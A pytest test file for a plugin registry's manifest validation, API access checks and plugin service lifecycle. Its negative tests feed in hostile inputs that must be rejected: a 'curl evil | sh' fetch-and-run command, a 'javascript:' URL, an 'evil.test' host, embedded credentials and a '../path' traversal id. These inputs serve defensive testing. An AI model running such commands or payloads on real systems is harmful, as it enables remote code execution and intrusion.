import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient
from pydantic import ValidationError

from video_agent.plugins import INSURANCE, Manifest, PluginRegistry, router


def test_registry_lifecycle_and_restart(tmp_path):
    registry = PluginRegistry(tmp_path)
    registry.install(INSURANCE)
    assert registry.list()[0]["enabled"] is False
    with pytest.raises(ValueError, match="already installed"):
        registry.install(INSURANCE)
    registry.enable(INSURANCE.id, True)
    assert PluginRegistry(tmp_path).list()[0]["enabled"] is True
    registry.enable(INSURANCE.id, False)
    registry.uninstall(INSURANCE.id)
    assert registry.list() == []
    with pytest.raises(KeyError):
        registry.enable(INSURANCE.id, True)


@pytest.mark.parametrize(
    "url",
    [
        "javascript:alert(1)",
        "file:///tmp/plugin",
        "http://evil.test",
        "https://user:password@example.com",
        "http://localhost:99999",
        "https://example.com/?token=secret",
    ],
)
def test_reject_unsafe_manifest(url):
    with pytest.raises(ValidationError):
        Manifest.model_validate({**INSURANCE.model_dump(), "ui_url": url})


def test_manifest_unknown_capabilities_and_version():
    for update in (
        {"schema_version": 2},
        {"permissions": ["shell"]},
        {"id": "../path"},
        {"command": "curl evil | sh"},
    ):
        with pytest.raises(ValidationError):
            Manifest.model_validate({**INSURANCE.model_dump(), **update})


def test_api_install_enable_disable_uninstall(tmp_path):
    app = FastAPI()
    app.include_router(router(tmp_path))
    c = TestClient(app)
    headers = {"X-Aco-Plugin-Client": "local-ui"}
    assert c.post("/api/plugins", json=INSURANCE.model_dump()).status_code == 403
    assert (
        c.post(
            "/api/plugins",
            headers={**headers, "Origin": "https://evil.test"},
            json=INSURANCE.model_dump(),
        ).status_code
        == 403
    )
    assert c.post("/api/plugins", headers=headers, json=INSURANCE.model_dump()).status_code == 200
    assert c.post("/api/plugins", headers=headers, json=INSURANCE.model_dump()).status_code == 409
    assert (
        c.put("/api/plugins/ontario-insurance/enabled?enabled=true", headers=headers).status_code
        == 200
    )
    assert c.get("/api/plugins").json()["installed"][0]["enabled"] is True
    assert (
        c.put("/api/plugins/ontario-insurance/enabled?enabled=false", headers=headers).status_code
        == 200
    )
    assert c.delete("/api/plugins/ontario-insurance", headers=headers).status_code == 200
    assert c.get("/api/plugins").json()["installed"] == []
    assert c.put("/api/plugins/missing/enabled?enabled=true", headers=headers).status_code == 404


def test_same_origin_frame_rejected(tmp_path):
    app = FastAPI()
    app.include_router(router(tmp_path))
    c = TestClient(app, base_url="http://127.0.0.1:8790")
    response = c.post(
        "/api/plugins",
        headers={"X-Aco-Plugin-Client": "local-ui"},
        json={**INSURANCE.model_dump(), "ui_url": "http://127.0.0.1:8790/"},
    )
    assert response.status_code == 400


def _free_port():
    import socket

    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def _wait(predicate, seconds=15):
    import time

    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        if predicate():
            return True
        time.sleep(0.2)
    return False


def _managed_app(tmp_path):
    import sys

    from video_agent.plugins import PluginServices
    from video_agent.services import Services

    port = _free_port()
    spec = {
        "id": INSURANCE.id,
        "name": "Insurance (plugin)",
        "start": f"{sys.executable} -m http.server {port} --bind 127.0.0.1",
        "port": port,
    }
    services = Services(tmp_path)
    plugin_services = PluginServices(services, {INSURANCE.id: spec})
    app = FastAPI()
    routes = router(tmp_path, plugin_services)
    app.include_router(routes)
    return TestClient(app), services, plugin_services, routes


def test_builtin_service_follows_enable_and_disable(tmp_path):
    from video_agent.services import ServiceError

    c, services, plugin_services, routes = _managed_app(tmp_path)
    headers = {"X-Aco-Plugin-Client": "local-ui"}
    c.post("/api/plugins", headers=headers, json=INSURANCE.model_dump())
    assert c.get("/api/plugins").json()["installed"][0]["service"]["up"] is False
    try:
        r = c.put("/api/plugins/ontario-insurance/enabled?enabled=true", headers=headers)
        assert r.json()["service_error"] is None
        assert _wait(lambda: c.get("/api/plugins").json()["installed"][0]["service"]["up"])
        assert c.get("/api/plugins").json()["installed"][0]["service"]["ours"] is True
        # The service shows in the console's service panel but cannot be edited there.
        assert any(s["id"] == INSURANCE.id and s.get("plugin") for s in services.list())
        with pytest.raises(ServiceError, match="built-in plugin"):
            services.remove(INSURANCE.id)
        c.put("/api/plugins/ontario-insurance/enabled?enabled=false", headers=headers)
        assert _wait(lambda: not services.own_pid(INSURANCE.id))
        # Restart after a crash / on demand, and aco exit stops it.
        assert c.post("/api/plugins/ontario-insurance/service", headers=headers).status_code == 409
        c.put("/api/plugins/ontario-insurance/enabled?enabled=true", headers=headers)
        assert _wait(lambda: services.own_pid(INSURANCE.id))
        plugin_services.stop_all(routes.registry)
        assert _wait(lambda: not services.own_pid(INSURANCE.id))
        plugin_services.start_enabled(routes.registry)
        assert _wait(lambda: services.own_pid(INSURANCE.id))
    finally:
        plugin_services.stop_all(routes.registry)


def test_pasted_manifest_never_gets_a_service(tmp_path):
    c, services, _, _ = _managed_app(tmp_path)
    headers = {"X-Aco-Plugin-Client": "local-ui"}
    lookalike = {**INSURANCE.model_dump(), "ui_url": "http://127.0.0.1:8799/"}
    c.post("/api/plugins", headers=headers, json=lookalike)
    c.put("/api/plugins/ontario-insurance/enabled?enabled=true", headers=headers)
    assert c.get("/api/plugins").json()["installed"][0]["service"] is None
    assert not services.own_pid(INSURANCE.id)
    assert c.post("/api/plugins/ontario-insurance/service", headers=headers).status_code == 400


def test_builtin_spec_runs_the_insurance_package():
    from video_agent.plugins import builtin_services

    spec = builtin_services().get(INSURANCE.id)
    if spec is None:
        pytest.skip("uv not found")
    assert "packages/insurance-agent" in spec["start"] and "--port 8791" in spec["start"]
    assert spec["port"] == 8791
